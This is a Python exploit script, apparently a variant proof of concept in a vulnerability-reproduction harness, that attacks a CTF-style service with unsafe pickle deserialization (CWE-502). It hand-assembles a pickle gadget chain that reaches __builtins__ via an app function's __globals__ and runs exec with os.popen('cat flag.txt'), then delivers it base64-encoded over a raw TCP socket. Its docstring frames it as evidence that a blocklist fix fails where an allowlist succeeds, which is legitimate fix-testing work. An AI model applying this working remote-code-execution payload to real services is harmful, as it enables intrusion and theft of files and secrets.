"""Variant (class: unsafe deserialization, CWE-502) - a second module-attribute gadget.

Same sink and entry point, reaching the builtins through yet another app attribute
(``view_members.__globals__``) and executing an ``os.popen`` read via ``exec``. It is a second
distinct gadget for the same flaw, showing the breadth of reachable attributes; like the PoC it
names ``view_members``, so the bad-fix control (which adds that name to its deny list) blocks it -
demonstrating that the blocklist can stop individual gadgets while variant_1 (a name the list does
not cover) still succeeds. Only an exact ``(module, name)`` allowlist closes the class.

Contract: as ``poc_target.py`` (argv[1] = edge URL -> raw TCP; ARES_RUN_FLAG = fresh flag; verdict
is the last stdout line + exit code; the flag is never printed).
"""
import base64
import os
import socket
import sys
import urllib.parse

flag = os.environ["ARES_RUN_FLAG"]
loc = urllib.parse.urlsplit(sys.argv[1])
HOST = loc.hostname or "127.0.0.1"
PORT = loc.port or 1337


def _g(module, name):
    return b"c" + module.encode() + b"\n" + name.encode() + b"\n"


def _u(s):
    b = s.encode("utf-8")
    return b"\x8c" + bytes([len(b)]) + b


def rce_payload(app_attr, builtin, cmd):
    return (b"\x80\x04"
            + _g("app", f"{app_attr}.__getitem__") + _u("__builtins__") + b"\x85" + b"R" + b"q\x00"
            + _g("app", "__setattr__") + _u("bdict") + b"h\x00" + b"\x86" + b"R" + b"0" + b"0"
            + _g("app", "bdict.__getitem__") + _u(builtin) + b"\x85" + b"R"
            + _u(cmd) + b"\x85" + b"R" + b".")


payload = rce_payload("view_members.__globals__", "exec",
                      'import os\nprint(os.popen("cat flag.txt").read())')
b64 = base64.b64encode(payload)


def until(sock, needle, cap=1 << 17):
    buf = b""
    while needle not in buf and len(buf) < cap:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    return buf


try:
    sock = socket.create_connection((HOST, PORT), timeout=25)
    sock.settimeout(15)
    out = until(sock, b"> ")
    sock.sendall(b"2\n")
    out += until(sock, b": ")
    sock.sendall(b64 + b"\n")
    out += until(sock, b"> ")
    sock.sendall(b"1\n")
    out += until(sock, b"> ")
    sock.sendall(b"3\n")
    try:
        out += sock.recv(1 << 16)
    except OSError:
        pass
    sock.close()
    body = out.decode("utf-8", "replace")
except (OSError, socket.timeout):
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
